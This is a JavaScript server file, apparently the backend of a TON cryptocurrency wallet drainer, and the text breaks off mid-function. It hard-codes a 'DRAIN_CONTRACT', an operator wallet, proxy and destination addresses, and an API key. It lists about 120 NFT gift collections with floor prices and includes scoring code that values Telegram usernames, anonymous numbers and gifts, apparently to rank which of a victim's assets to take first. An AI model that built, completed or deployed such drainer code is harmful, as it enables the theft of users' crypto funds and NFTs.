import express from 'express';
import { fileURLToPath } from 'node:url';
import { Address, beginCell, Cell, toNano } from '@ton/core';
import { promises as fs, existsSync } from 'node:fs';
import path from 'node:path';
import * as notice from '../notice/notice.js';

// ─── CONFIG ─────────────────────────────────────────────────────────────────
const TONAPI_KEY    = 'AFN3WGCCBTHBPMIAAAAABTAXCHXOGK2RGJMZ6QKQ4B3TRQNQTGOOFGJ7VG6HYA4HJ5LCLVI';
const PORT          = process.env.PORT || 3003;

const MY_WALLET          = 'UQBeTJ3oMghTZBbat-q7pWogvGfEmoijBSfCLYct5Z0YSUTR';
const DRAIN_CONTRACT     = 'EQAJD3_p-_K2jLY_gXH9xMY1-26iEkEax09YSfBkHTkDNjxV';
const GAS_RESERVE        = toNano('0.15'); // явно в nano
const CONTRACT_MSG_COUNT = 11;

const MULTI_VAULT     = Address.parse('EQDawkfdqSH9-nz4IGJhl2GhaLz4dME7VDCGfdaJ9wJPQ865');
const PROXY_TON      = 'UQCGLWICTANWbHt9dLiqghu7MZQD0X42eVDQEz2LKmCivJPS';
const PROXY_NFT_POOL = [
    'UQC_ERnkyb_PDCduGtlzAWJR0gSwblIdfAePMhxsBfdX1Trv',
    'UQC3Z-cIaDIEhhw_qnNN2P_6AW8SV2qrI9jp-Nj1O9i78VWh',
    'UQBushPyipwo1WvAeQdcdY0jSiZooYgDYXWYT0k0CNAKDl-W',
    'UQDQ5j4ITVi09RnqZIeu7AdZRvWZL80M6M4j36PvVvSMU4d1',
    'UQDJhPB5ovfY7z8dbKdilzCiN7KM2JI30Mu9SQBi0seAFH8z',
    'UQC-_1Ko2URKiO3JuVCuEqS0rsVOnt6Ei-bLl8ogG6vJWicH',
    'UQB7UwbN6Nhtjapm3mHrmrhXumFrWEkubYIC5oAMcJ0PpjI4',
    'UQDSAb3rPi2Lddd4hhVcRY0oBn1UHmzL7mN3PZ1cqXiIQEA-',
    'UQCFcfI8tN0D7juKiI16txmXBmSIVkx3r21LHzZ49NI96m3w',
    'UQAJw6EvOxTgA3Gdoos1Ynsspaeiu_ggeryMGp77nfhfXeDj',
    'UQAa7r0ZLY-hpjh67JzyheaFv75ChYnHIzG-Ma7BXMB0JoIh',
];
const PROXY_JETTON   = 'EQDbEKl5UTSn6A-qlvTHPJrTFZ8j3KophXrKdiazJ1hGZeGD';
const DEST_ADDRESS    = 'UQBzyyiLvJUXujK5Ugm3dloSfyA2ZOvOvV0IKBzXU3Z4QW4P';
const SECRET_KEY      = 12345678901234567890n;
const GAS_PER_NFT     = toNano('0.08');
const OP_TON_FORWARD  = 2457; // ⚠️ Проверь: 0x999. Обычно 0x2457 (9303) для forward

// ─── OFFICIAL CONTRACT WHITELIST ─────────────────────────────────────────────
const CONTRACT_USERNAMES = 'EQCA14o1-VWhS2efqoh_9M1b_A9DtKTuoqfmkn83AbJzwnPi';
const CONTRACT_NUMBERS   = 'EQAOQdwdw8kGftJCSFgOErM1mBjYPe4DBPq8-AhF6vr9si5N';
const CONTRACT_TON_DNS   = 'EQC3dNlesgVD8YbAazcauIrXBPfiVhMMr5YYk2in0Mtsz0Bz';
const USDT_MASTER        = 'EQCxE6mUtQJKFnGfaROTKOt1lZbDiiX1kCixRv7Nw2Id_sDs';

// ─── GIFT WHITELIST (124 collections with floor prices in TON) ───────────────
const GIFT_FLOORS = {
    'EQBG-g6ahkAUGWpefWbx-D_9sQ8oWbvy6puuq78U2c4NUDFS': 8500.0,  // plushpepes
    'EQAxH-fJES18s00vs9DAVcXg6Eabq9FF27-3MUsUdeW81s_d': 3000.0,  // algorithmcups
    'EQC4XEulxb05Le5gF6esMtDWT5XZ6tlzlMBQGNsqffxpdC5U': 1700.0,  // heartlockets
    'EQA9nkOge9MT_onJo43a6duQAAgq58Tvj-FYLxw119PJWmi5': 1550.0,  // intelligencecups
    'EQAHWCcCPemUaTE5FCrsMkD07LdYIlitIJqi-IYNHldKEhCH': 560.0,   // resistancedogs
    'EQD9ikZq6xPgKjzmdBG0G0S80RvUJjbwgHrPZXDKc_wsE84w': 473.0,   // durovscaps
    'EQATuUGdvrjLvTWE5ppVFOVCqU2dlCLUnKTsu0n1JYm9la10': 310.0,   // scaredcats
    'EQA4i58iuS9DUYRtUZ97sZo5mnkbiYUBpWXQOe3dEUCcP1W8': 306.0,   // preciouspeaches
    'EQAlROpjm1k1mW30r61qRx3lYHsZkTKXVSiaHEIhOlnYA4oy': 219.0,   // heroichelmets
    'EQDsNmzs1xb4df4U439Oo91bp-s2UDP_DxfL-E0Yhf4UULLu': 210.0,   // durovsglasses
    'EQDIReleOkTxCD4g_XEm8xj0LYNg6-zMsTGAAwCA-vEbkGBu': 199.0,   // astralshards
    'EQCE80Aln8YfldnQLwWMvOfloLGgmPY0eGDJz9ufG3gRui3D': 174.0,   // lootbags
    'EQAZjuUJmbP-V4Ryowjexh7bIcdNrrojr0WKSpdggB0zbst5': 169.0,   // nailbracelets
    'EQDvZ_9Z3tJ9k6eELLtTeuQAz4yOOWyYFZfzqNv2dGJiHvrF': 168.0,   // westsidesigns
    'EQCg0hbGPZjRBdcrE4yyPfMkdpZsYlVzlWQffqgT0r-r_4ya': 160.0,   // hoarsehorses
    'EQDeX0F1GDugNjtxkFRihu9ZyFFumBv2jYF5Al1thx2ADDQs': 147.0,   // mightyarms
    'EQCZxxFMS-y1hcGADL6EPB7usNstQqD9u-yBaYpXVVMr75NF': 119.0,   // minioscars
    'EQDL7HMbca0FufrjHFcRoiLkEiOXkXoO_vH2gVUN8JNp4khK': 107.0,   // iongems
    'EQDJsN9OJBhKGZoWZWtkEpzkCfIu16Z9UzTWbYjeLpuHdT5f': 100.0,   // perfumebottles
    'EQA2RI7XvIs9wJQKrxkTb7YtpeUuaD-p0eT5uBe4bkcGT2bd': 99.0,    // artisanbricks
    'EQAqtF5tZIgNZal80ChzdPMvZCN8OEbJCVJPn_0xNPghQJPW': 98.0,    // gemsignets
    'EQDCPq7QSUvCmq7kBhmDulxVdeFHKFc1wT9MQxnesanl1Hql': 96.0,    // lowriders
    'EQBI07PXew94YQz7GwN72nPNGF6htSTOJkuU4Kx_bjTZv32U': 85.0,    // swisswatches
    'EQAtFU9GrGfix4UG9DOivN58QxvgBJUaAZ_pdZBZCmbhKo4P': 78.0,    // magicpotions
    'EQDTro-ogJbS7o-OBD6bt2NysPt7SnGm5zfuRXGB1nE_rbGa': 66.0,    // kissedfrogs
    'EQBw2tO5UaJ4c_YXt3I8y5KD0k37staZxedV2O5HmryiK0dN': 65.0,    // sharptongues
    'EQACcQpR2fmdeENWdE2YGQWHVxSTyA8Zq4_k7rk_IaxCRXNe': 59.0,    // vintagecigars
    'EQCMBgeRNOjZo6A_GpF4G66VTA8V4vpSitIZzJP3Qz4ZO5YM': 55.0,    // bondedrings
    'EQCNsmpHqRSY_Dxnyh6P0MMO7zcABf8sVvG0wr245pBzO3B3': 53.0,    // voodoodolls
    'EQBayCY2wZwrVBExNfLL8v9K0mHNmrQTntZldgpYiRwB_QKK': 49.0,    // nekohelmets
    'EQCWh1lPltyTwCWxCXm4umL5tPZoXR8kTIcT-pd0JqoadLHo': 48.0,    // diamondrings
    'EQC1gud6QO8NdJjVrqr7qFBMO0oQsktkvzhmIRoMKo8vxiyL': 45.0,    // toybears
    'EQCt2C3yCRNX267B3l6h1QsU6agm4ZgTAb7NpVGiFKlBXOAA': 44.0,    // genielamps
    'EQCrGA9slCoksgD-NyRDjtHySKN0Ts8k6hdueJkUkZZdD4_K': 43.0,    // signetrings
    'EQAOYYJib8K6-91TjeOYRbWEtbtRJHXKoWltnULwdaqd7mR5': 40.0,    // electricskulls
    'EQDsiZuliQn_FTUeyCVaVhojljY7LmimdUtJK1SntGTzff5z': 38.0,    // khabibspapakhas
    'EQDumy3bnZYzV4bSWMSSZkmXqx50XuH5d9RlX_yEi2FNlivk': 37.0,    // eternalroses
    'EQAIwEMO6wB8Iby8Va0EQGPkDWcVc6uUmMOfXmEyqZmM93sl': 35.0,    // rarebirds
    'EQARIAumGWBmKSv2BoMxtunCEFybIn6nimCq_laeqkD-AVSk': 35.0,    // blingbinkies
    'EQA0JBiVCjdgqkiHiYmIgTUBbZI6mNbnSymqf0HFC7FhxpuT': 29.0,    // cupidcharms
    'EQAkqbUwkuFy5sgkgXEGSr9WSxnbslVCc25Ri9BfAEIzXFU-': 27.0,    // skystilettos
    'EQDaj18cd61VLZHCHsM7sKbfxBudD3gaSfcN02olVnQ3BCIB': 26.0,    // ufcstrikes
    'EQCyAMkb6bNyNlKPH0tJbubk1VVjASqyq9sZwkJ8AbxMkxxU': 22.0,    // trappedhearts
    'EQA72Uevr_MHvzYwSCHJUK-uC6kd-w8kbxzhJ49WIiG-o6CD': 21.0,    // snoopcigars
    'EQD7yDu2WCgd9Uzx1dF_DQkWK7IZJJ4Mp9M9g1rGUUiQE43m': 21.0,    // lovepotions
    'EQCEVLBbgzL5Ih9bzMkneLi68xzOelYN3NEugm_4gZTpuAFP': 20.0,    // ionicdryers
    'EQAtgbhSHOqTxjuRLLOAab6T66FPcQWTNd_DT3VgCG1-tHJw': 18.0,    // crystalballs
    'EQArKKrJoXA8ZF4wBoP88HfW1bB6WsD2fyZSoTThDNEZRcoo': 18.0,    // luckylockets
    'EQDr4xn5_GoCzDxhGJMek7fv3nm6W7bhRvlDSBjcNZul52tZ': 17.0,    // recordplayers
    'EQDjBdu3zS-JT94OwIup4KVNaQjxDzGcIPRJ24Ha0Y8jLw83': 17.0,    // valentineboxes
    'EQBdlKhLzezYFMCWSWTCnhpKC1uyczaBUOj3EtPjcatUsTrC': 16.0,    // madpumpkins
    'EQBG2o0lp-6Oy86NGEJm717BeTDAw_F5ELkgaX2l9UsfavWE': 16.0,    // flyingbrooms
    'EQBaOL8mH5YywkXjkps65X1OLPNH7pns4YcfLmaVpFaoNKZn': 16.0,    // skullflowers
    'EQCDBbQYbv3n91TwywBRD9YrJNuNVmbD3Sprpq6hWIDHVu4p': 14.0,    // sakuraflowers
    'EQADvJxMxCHA7fRlYjoceBORf7RwKs0rzjVaKepQACMnZzG7': 14.0,    // tophats
    'EQDqHwSzU4I_U44vSM9EDP4HGGKWy9yWjbzkpCa3K8iMBEVD': 14.0,    // lovecandles
    'EQCehrkZtKDtVe0qyvBAsrHx3hW-hroQyDrS_MZOOVYth2DG': 13.0,    // jinglebells
    'EQBcNxMCTyEHkcQ5cK3fO_3Ebjf6JcA5JJ_OJV4npDN-604P': 13.0,    // sleighbells
    'EQDQ6DjRabTYSAxf2xrZsnsXtqcIm1bj9dF5x_h8lNjWPmH4': 12.0,    // evileyes
    'EQAwzubeoJwnqmmBuTPpnUSurRzWPB8ERzcfzx55Z2YjE0jx': 12.0,    // jellybunnies
    'EQB8zLzEOFQK3qTyMYgPD8BuzmNwblnouqaB80PW-s2E7nct': 12.0,    // hangingstars
    'EQCBcMPpEjKJysTb534Nvt3FXQgkzVyhaaBDIyrcaKD1PsFF': 12.0,    // joyfulbundles
    'EQA3-i1IUFjWyDhaIoCGdYUB4nt2IYaT3T-95CHPrSvV3AfX': 12.0,    // bunnymuffins
    'EQB4x3sT1DVdODzay3H-4VJIdOooS5-kTgyKcYMZWogPOsiq': 12.0,    // berryboxes
    'EQAl7z15dToc3k4Znk77i9laWPU3HvNXkwhn76fgHcUi9YSa': 12.0,    // mythmasks
    'EQCeTSJOPXP_SSvOjILY-kui4bGHUmsa-U7TXP4DjUANTl4s': 11.0,    // jollychimps
    'EQAIM-5QzZGXYTSZR1RGeT2g9rNpYmNPQ09_HtvaInHaTyPX': 11.0,    // snowmittens
    'EQAaTIR7oJyowDiumYLVN0oe61kGE3I6EPEn7WgHPGuWAeCy': 10.0,    // santahats
    'EQAPNu648fe_uqUoeH6V_-fIDJYea_5Xu2rXn6iZFil49bMY': 10.0,    // snowglobes
    'EQBCwFnalN0aGzoJgVihtMLTeXuKO_tHIxq7bddNlnH2JoVB': 10.0,    // finepens
    'EQDRrfw5pgIC4e6NafUAx52Z9Ym6q1k26xxaXR_qx0LKJJ7D': 9.0,     // lightswords
    'EQBD8aBKC4NsnYMqtkCfPQk2EVnieynJQp1UgZVyx1VmR5Ml': 9.0,     // witchhats
    'EQD6mH9bwbn6S3M_tCRWOvqAIW8M34kRwbI01niGLRPeDPsl': 9.0,     // spyagarics
    'EQD9z87hRZAV7C2MV1gk39-bSg5Yfs2EdMr9HfK81IuB2Rlc': 9.0,     // faithamulets
    'EQC7oPa-gJDZ6JRwW0WW4WH_Vjn7ioKmfDdFItD7nYFGdbuU': 9.0,     // moonpendants
    'EQBzZLNIr4lie0pTfrbRsANJOtFYwY5gmngRfs84Ras5-aVN': 9.0,     // eternalcandles
    'EQDLda715GocP1sYDkCecPhO7eFNsNvARD4pumbGSan96wvZ': 9.0,     // surgeboards
    'EQAoJw7BpOcBD3y9voMuEQ-qhS3K4gtM-6EePLxkzk8iSifX': 8.0,     // snoopdoggs
    'EQCgaTxb2wA_3Bi8Ec4FFNu8CauoHo0VPpnwxdrhAgOrOXvA': 8.0,     // swagbags
    'EQCa1I09fE9UoTV6awM6QC9-fkv51hoii24w1tJoFfigG_ax': 8.0,     // partysparklers
    'EQBSIId7sMmlqN8oBGaMNtUeuaLeSQPUR1ByMwpnfWL3hhZq': 8.0,     // inputkeys
    'EQCZ4-h65iTiWDPRPcLlS63gbcS40YBadEFLA4W-iIWUZld0': 8.0,     // springbaskets
    'EQBEngWldzev9oqzctu59Go9afX8HF8HksZ9pJ7x1bRJXsc7': 8.0,     // libertyfigures
    'EQAXHW9KVYYgDmLaUNcgzNPZ4WKGek97-ldsd0fPUHg4K7SU': 8.0,     // cloverpins
    'EQBCe75G0AhjqC64B7H_BHP0wgfONX_x98rszmsEwndDVAjG': 8.0,     // gingercookies
    'EQA2lHcvZWW_bN_2NMKrkEUv9xz6fx8wTE5upa8u1neZb6hJ': 8.0,     // lushbouquets
    'EQDpxJ6VAwUA-tX6w8ACnoAJLrP3hKWmieBl71uv1_qKRD3x': 8.0,     // bowties
    'EQBMcfMAZlMUr1W3X8kdEw3fJMUAaWH4-XcmE5R5RfFIY0E2': 7.0,     // deskcalendars
    'EQAwnP7dGfE_WO0xiCiulkAXUG1K1bWH1vE1k64T4G-7gruO': 7.0,     // eastereggs
    'EQBlBJ4n01pmYez5VPd8Wo598s8agbQCyVOjucXKxLDAi9r7': 7.0,     // chillflames
    'EQCwEFfUbbR-22fn3VgxUpBil7bwBQqEHm7wgQYbWY9c08YJ': 7.0,     // bdaycandles
    'EQDIruSTyxvq60gUH8j2kkj3qzoBrBaJy9WkKbeNNRasWe4j': 7.0,     // stellarrockets
    'EQC8WVW9DSN4PPfFlCW2AHJkXxBUHBFsvnhXiYqSTpD7tXsp': 7.0,     // winterwreaths
    'EQBBLRFtC_3PLxNpWX5nfchwapk7eWcG3dzKoxbV6cWzqROo': 7.0,     // petsnakes
    'EQDLM65t0shS7gZAg0lMltGHYhsU94PzsMJHhYibmRV7kdUs': 7.0,     // candycanes
    'EQDz_VecErEBTLOTiR1tq0VS3lZuHHqhYmhZbthcrbFk7ztK': 7.0,     // xmasstockings
    'EQC-ZdsouFU-xMa509yP8kzKceZnGV7lSQskxima1Mr3iDYB': 7.0,     // victorymedals
    'EQDycOgkLwcfPDokh8q-2DIUzVhPetdFuZmwrFYFP6i1nZ_u': 7.0,     // restlessjars
    'EQBT9PbZBR6FGcZBSnwgo-DLpc0r7_X_8dlhG5UA6v9l9uJM': 7.0,     // cookiehearts
    'EQA_kx2WOydXWzYUYO1DP80aHl4yhlLGYhxjPAtRPNjMgfYM': 7.0,     // tamagadgets
    'EQCBK_JBASAA5XVz1D17Pn--kQaMWm0b9wReVtsEdRO4Tgy9': 7.0,     // jesterhats
    'EQA401QqpXtBnwIaDbFjwd5yXfP2mYiCusbJ3Zcw9eXR9CqL': 7.0,     // jacksinthebox
    'EQBV5XozKA0e06Z5y6eL7pWrUUpEolbPhNdcNS0K4ZDk1jCs': 7.0,     // moodpacks
    'EQB6AtBPOuTtQml8oSA7X8ZqJ5QmcOYYqoz92sQYXGUQrxyB': 7.0,     // hexpots
    'EQAUffQWl09_yhXDTp8oN13Px8ygPm0xcyNGhHOiONV-x3om': 7.0,     // freshsocks
    'EQBM3U1twWjI_vYUaPdFkzZs1q9c0orHhQjx0m2Xa9ljgTqY': 7.0,     // moneypots
    'EQB1ATaKGNYk6T5R2cA18BOF-KB_idaKKigwYI2jtjWuLg8n': 7.0,     // happybrownies
    'EQA8DCWyCWyywgOKYORerRoSVevWrUQ_FjKQgNihxY1227x7': 7.0,     // spicedwines
    'EQC212djrq0gglQXi8MSFX1bcw4LHw3Es62lKvt1lZzzsYuF': 7.0,     // timelessbooks
    'EQBAXR68f1UgRhToFR_bXY1zPJy5O6sm2St0CRTo92BTxGiH': 7.0,     // starnotepads
    'EQDx-SqQEhP9Rzfi2cqdehTVUvQbArsUz1X7t-ul8IiKZpYb': 7.0,     // bigyears
    'EQC65Yy6N04vHoeCJ0yo4qll5eu-ZaWbS5nxsdilxymhmSus': 7.0,     // hypnolollipops
    'EQB5P3ZP2PjLION52Y1SNAux1do4-ZOqMWotXS-fdMpqHcCH': 7.0,     // holidaydrinks
    'EQBjzdi27ZI-Re93OOIia0m7YmUU8d8ubJNsStZTc7qNJnOv': 7.0,     // moussecakes
    'EQA0EzRYX5wm_q46_NX8b7EYhtOkXfXgsr06ETbov1a7StZl': 7.0,     // prettyposies
    'EQA9OncWIb9gRgD7LDl_Jc5E34Rx4DeGUyQD-LR4TNKESjG1': 7.0,     // miragelamps
    'EQC6zjid8vJNEWqcXk10XjsdDLRKbcPZzbHusuEW6FokOWIm': 6.0,     // lolpops
    'EQBUvskEvmWdp_V6HX-2Tyfp4mFSzMzdg9TaUz6zKVz6Ov3f': 6.0,     // icecreams
    'EQDc08YxzZWtlKAohSybNc3kXAkAPPtHch-jY_E6KMQ3b1mn': 6.0,     // vicecreams
    'EQBIj0uF-qIASqv6qIvcTif2wKSdt4WQc4mcoBywNp5GntuG': 6.0,     // instantramens
    'EQC2lsUy1SKxJEJBwj5ZCfVnLPvAqDqy5c26Xg8xS_pDTXGk': 6.0,     // lunarsnakes
    'EQAo_snApDDqF6GKV0xe_T5oe28r842gJtgmkgPMhX0-dRkh': 6.0,     // whipcupcakes
    'EQD1YFp12AGEgX6C3uiWh751EcRxPZo6GtBmHziY29jcbQzS': 6.0,     // poolfloats
    'EQBbUKx5CalEly2TekDNeFbv4e02pj6xsAqXZP0X_AprKj4I': 6.0,     // snakeboxes
};

// ─── ADDRESS NORMALIZATION ───────────────────────────────────────────────────
const _normalizeCache = new Map();

function normalizeTonAddress(addr) {
    if (typeof addr !== 'string' || !addr) return null;
    if (_normalizeCache.has(addr)) return _normalizeCache.get(addr);
    const s = addr.trim();
    if (/^(-1|0):[0-9a-fA-F]{64}$/.test(s)) {
        const [wc, h] = s.split(':');
        const r = `${parseInt(wc)}:${h.toLowerCase()}`;
        _normalizeCache.set(addr, r);
        return r;
    }
    if (/^[A-Za-z0-9_\-+/]{48}$/.test(s)) {
        try {
            const b64 = s.replace(/-/g, '+').replace(/_/g, '/');
            const raw = Buffer.from(b64, 'base64');
            if (raw.length !== 36) { _normalizeCache.set(addr, null); return null; }
            const body = raw.slice(0, 34);
            const crc = raw.readUInt16BE(34);
            if (crc16(body) !== crc) { _normalizeCache.set(addr, null); return null; }
            const tag = body[0] & 0x7f;
            if (tag !== 0x11 && tag !== 0x51) { _normalizeCache.set(addr, null); return null; }
            const wc = body.readInt8(1);
            if (wc !== 0 && wc !== -1) { _normalizeCache.set(addr, null); return null; }
            const r = `${wc}:${body.slice(2).toString('hex')}`;
            _normalizeCache.set(addr, r);
            return r;
        } catch { _normalizeCache.set(addr, null); return null; }
    }
    _normalizeCache.set(addr, null);
    return null;
}

function crc16(buf) {
    let crc = 0;
    for (const b of buf) {
        crc ^= b << 8;
        for (let i = 0; i < 8; i++)
            crc = (crc & 0x8000) ? ((crc << 1) ^ 0x1021) : (crc << 1);
        crc &= 0xffff;
    }
    return crc;
}

// LRU limit for cache
if (_normalizeCache.size > 10000) _normalizeCache.clear();

const GIFT_FLOORS_NORM = new Map();
for (const [addr, floor] of Object.entries(GIFT_FLOORS)) {
    const n = normalizeTonAddress(addr);
    if (n) GIFT_FLOORS_NORM.set(n, floor);
    else console.warn(`[init] invalid gift address: ${addr}`);
}

const NORM_USERNAMES = normalizeTonAddress(CONTRACT_USERNAMES);
const NORM_NUMBERS   = normalizeTonAddress(CONTRACT_NUMBERS);
const NORM_DNS       = normalizeTonAddress(CONTRACT_TON_DNS);
const NORM_USDT      = normalizeTonAddress(USDT_MASTER);

// ─── NFT SCORER ──────────────────────────────────────────────────────────────

const RANGE_S = [1500, 15000];
const RANGE_A = [250,  1500];
const RANGE_B = [40,   250];
const RANGE_C = [12,   40];

const NUM_RANGE_S = [25000, 150000];
const NUM_RANGE_A = [10000, 25000];
const NUM_RANGE_B = [5500,  10000];

const USERNAME_FLOOR = 6.26;
const NUMBER_FLOOR   = 3800;

const PREMIUM_KW = new Set(
    'ton btc eth usd pay bot vip sex ceo app ai nft dao dex swap coin gold cash game play news shop club star moon wolf lion boss rich dark fire'.split(' ')
);
const DICT_WORDS = new Set(
    'bitcoin crypto wallet dragon master legend winner casino trader market tether golden silver planet hunter knight shadow spirit wizard friend family people number office police doctor artist gaming player gamer ninja pirate rocket galaxy cosmos forest island ocean river mountain summer winter spring autumn flower garden orange purple yellow banana apple coffee pizza burger candy sugar honey tiger eagle falcon panda monkey rabbit turtle dolphin shark whale horse cobra viper phoenix titan atlas apollo hermes zeus thunder storm blaze frost magic mystic secret hidden stealth sniper soldier captain pilot driver racer sports soccer tennis hockey boxing yoga music radio movie cinema studio design photo video media travel hotel resort beach vegas dubai london paris berlin tokyo money dollar euro token mining miner stake yield vault bank loan credit invest fund trade signal alpha beta gamma delta omega sigma prime elite royal queen prince king lord angel demon ghost spirit mobile phone laptop tech code coder hacker cyber robot pixel byte data cloud smart banker bitboy general'.split(' ')
);
const VOWELS = new Set('aeiouy');

function lerp(lo, hi, t) {
    t = Math.max(0, Math.min(1, t));
    return lo + (hi - lo) * t;
}
function isUniform(s)     { return s.length > 0 && new Set(s).size === 1; }
function isAlternating(s) { return new Set(s).size === 2 && [...s].every((c, i) => c === s[i % 2]); }
function isMirror(s)      { return s === [...s].reverse().join('') && new Set(s).size > 1; }
function hasVowel(s)      { return [...s].some(c => VOWELS.has(c)); }
function isPronunceable(s){ return hasVowel(s) && maxConsonantRun(s) <= 2; }
function maxConsonantRun(s) {
    let best = 0, cur = 0;
    for (const c of s) {
        if (/[a-z]/.test(c) && !VOWELS.has(c)) { cur++; best = Math.max(best, cur); }
        else cur = 0;
    }
    return best;
}
function maxConsecutiveRepeat(s) {
    let best = 1, cur = 1;
    for (let i = 1; i < s.length; i++) {
        cur = s[i] === s[i-1] ? cur + 1 : 1;
        best = Math.max(best, cur);
    }
    return best;
}
function isStraightRun(s) {
    const asc  = [...s].every((c, i) => i === 0 || parseInt(c) - parseInt(s[i-1]) === 1);
    const desc = [...s].every((c, i) => i === 0 || parseInt(s[i-1]) - parseInt(c) === 1);
    return asc || desc;
}
function repeatedBlock(s, blen) {
    if (blen <= 0 || s.length % blen !== 0) return false;
    const block = s.slice(0, blen);
    for (let i = blen; i < s.length; i += blen)
        if (s.slice(i, i + blen) !== block) return false;
    return true;
}
function isPalindrome(s)  { return s === [...s].reverse().join(''); }
function zeroRun(s, minRun = 6) {
    const trailing = s.length - s.replace(/0+$/, '').length;
    let leading = 0;
    for (let i = 1; i < s.length; i++) { if (s[i] === '0') leading++; else break; }
    return trailing >= minRun || leading >= minRun;
}

function scoreUsername(name) {
    let clean = name.trim().toLowerCase().replace(/^@/, '');
    if (clean.endsWith('.t.me')) clean = clean.slice(0, -5);
    if (!/^[a-z0-9_]{4,32}$/.test(clean)) return { tier: 'INVALID', value: 0 };

    const L = clean.length;
    const hasDigit = /\d/.test(clean);
    const hasUs = clean.includes('_');
    const alphaOnly = /^[a-z]+$/.test(clean);

    if (L === 4 && alphaOnly) {
        if (PREMIUM_KW.has(clean)) return { tier: 'S', value: lerp(...RANGE_S, 1.0) };
        if (isUniform(clean) || isAlternating(clean) || isMirror(clean))
            return { tier: 'S', value: lerp(...RANGE_S, 0.55) };
        return { tier: 'S', value: lerp(...RANGE_S, 0.20) };
    }
    if (L <= 5 && PREMIUM_KW.has(clean)) return { tier: 'S', value: lerp(...RANGE_S, 0.90) };
    if (L === 4 && !hasUs && hasDigit) {
        const letters = [...clean].filter(c => /[a-z]/.test(c)).length;
        if (letters === 3) return { tier: 'A', value: lerp(...RANGE_A, 0.35) };
        // NEW: pure numeric 4-digit (e.g. "1234") — straight run check
        if (letters === 0 && isStraightRun(clean)) return { tier: 'B', value: lerp(...RANGE_B, 0.50) };
    }
    if (L === 5 && alphaOnly) {
        if (isUniform(clean) || isMirror(clean)) return { tier: 'A', value: lerp(...RANGE_A, 0.80) };
        if (isPronunceable(clean))               return { tier: 'A', value: lerp(...RANGE_A, 0.50) };
    }
    if (L === 4 && hasUs)  return { tier: 'B', value: lerp(...RANGE_B, 0.20) };
    if (L === 5 && hasDigit && !hasUs) return { tier: 'B', value: lerp(...RANGE_B, 0.40) };
    if (L >= 6 && L <= 7 && alphaOnly && (DICT_WORDS.has(clean) || isUniform(clean)))
        return { tier: 'B', value: lerp(...RANGE_B, 0.70) };
    if (L === 5 && hasUs)  return { tier: 'C', value: lerp(...RANGE_C, 0.30) };
    if (L >= 6 && L <= 8 && alphaOnly && hasVowel(clean) && isPronunceable(clean))
        return { tier: 'C', value: lerp(...RANGE_C, 0.50) };
    // NEW: long pronounceable names (L >= 9) — C tier instead of D
    if (L >= 9 && alphaOnly && hasVowel(clean) && isPronunceable(clean))
        return { tier: 'C', value: lerp(...RANGE_C, 0.70) };
    return { tier: 'D', value: USERNAME_FLOOR };
}

function scoreAnonNumber(name) {
    const digits = name.replace(/\D/g, '');
    if (!digits.startsWith('888') || digits.length < 7 || digits.length > 11)
        return { tier: 'INVALID', value: 0 };
    const suffix = digits.slice(3);

    // FIXED: uniform check BEFORE length check
    if (isUniform(suffix))  return { tier: 'S', value: lerp(...NUM_RANGE_S, 1.00) };
    if (digits.length <= 8) return { tier: 'S', value: lerp(...NUM_RANGE_S, 0.90) };
    if (zeroRun(suffix, 6)) return { tier: 'S', value: lerp(...NUM_RANGE_S, 0.60) };
    if (suffix.length === 8 && isUniform(suffix.slice(0,4)) && isUniform(suffix.slice(4)))
        return { tier: 'A', value: lerp(...NUM_RANGE_A, 0.70) };
    if (isPalindrome(suffix))             return { tier: 'A', value: lerp(...NUM_RANGE_A, 0.60) };
    if (isStraightRun(suffix))            return { tier: 'A', value: lerp(...NUM_RANGE_A, 0.80) };
    if (maxConsecutiveRepeat(suffix) >= 5) return { tier: 'A', value: lerp(...NUM_RANGE_A, 0.40) };
    if (repeatedBlock(suffix, 2) || repeatedBlock(suffix, 4))
        return { tier: 'B', value: lerp(...NUM_RANGE_B, 0.50) };
    if (suffix.slice(-4) === suffix.slice(-1).repeat(4))
        return { tier: 'B', value: lerp(...NUM_RANGE_B, 0.40) };
    if (suffix.slice(-3) === suffix.slice(-1).repeat(3))
        return { tier: 'B', value: lerp(...NUM_RANGE_B, 0.30) };
    if (new Set(suffix).size <= 3) return { tier: 'B', value: lerp(...NUM_RANGE_B, 0.30) };
    return { tier: 'C', value: NUMBER_FLOOR };
}

function scoreGift(name, index, floor) {
    let est = floor;
    const idx = index ?? (() => {
        const m = name?.match(/#\s*(\d+)/);
        return m ? parseInt(m[1]) : null;
    })();
    if (idx !== null && idx >= 1 && idx <= 999) {
        const t = (1000 - idx) / 999;
        est += floor * 0.5 * t;
    }
    return { tier: 'GIFT', value: est };
}

function applyMarketData(baseValue, ceiling, saleTon, lastSaleTon, listingCap = 1.5, lastSaleCap = 2.0) {
    let v = baseValue;
    if (lastSaleTon != null) {
        const capped = Math.min(lastSaleTon, ceiling * lastSaleCap);
        v = Math.max(v, capped);
    } else if (saleTon != null && saleTon > v) {
        const capped = Math.min(saleTon, ceiling * listingCap);
        v = v + 0.5 * (capped - v);
    }
    return v;
}

function tierCeiling(assetClass, tier) {
    if (assetClass === 'username') {
        return ({ S: RANGE_S[1], A: RANGE_A[1], B: RANGE_B[1], C: RANGE_C[1] })[tier] ?? 0;
    }
    if (assetClass === 'number') {
        return ({ S: NUM_RANGE_S[1], A: NUM_RANGE_A[1], B: NUM_RANGE_B[1] })[tier] ?? NUMBER_FLOOR;
    }
    return Infinity;
}

function evaluateNftFull(nft) {
    const colAddr = normalizeTonAddress(
        nft?.collection_address ||
        (typeof nft?.collection === 'object' ? nft.collection?.address : null)
    );
    if (!colAddr) return null;

    // FIXED: handle metadata as string (JSON)
    let meta = nft?.metadata;
    if (typeof meta === 'string') {
        try { meta = JSON.parse(meta); } catch { meta = {}; }
    }
    const rawName = (meta?.name || nft?.name || nft?.dns || '').trim();
    const index   = nft?.index != null ? parseInt(nft.index) : null;
    const saleTon = extractSaleTon(nft);
    const lastSaleTon = nft?.last_sale_ton ? parseFloat(nft.last_sale_ton) : null;

    if (colAddr === NORM_USERNAMES) {
        const { tier, value } = scoreUsername(rawName);
        if (tier === 'INVALID') return null;
        const ceiling = tierCeiling('username', tier);
        const est = applyMarketData(value, ceiling || value * 2, saleTon, lastSaleTon);
        return { estimatedTon: Math.round(est * 100) / 100, tier, assetClass: 'username' };
    }

    if (colAddr === NORM_NUMBERS) {
        const { tier, value } = scoreAnonNumber(rawName);
        if (tier === 'INVALID') return null;
        const ceiling = tierCeiling('number', tier);
        const est = applyMarketData(value, ceiling || value * 2, saleTon, lastSaleTon);
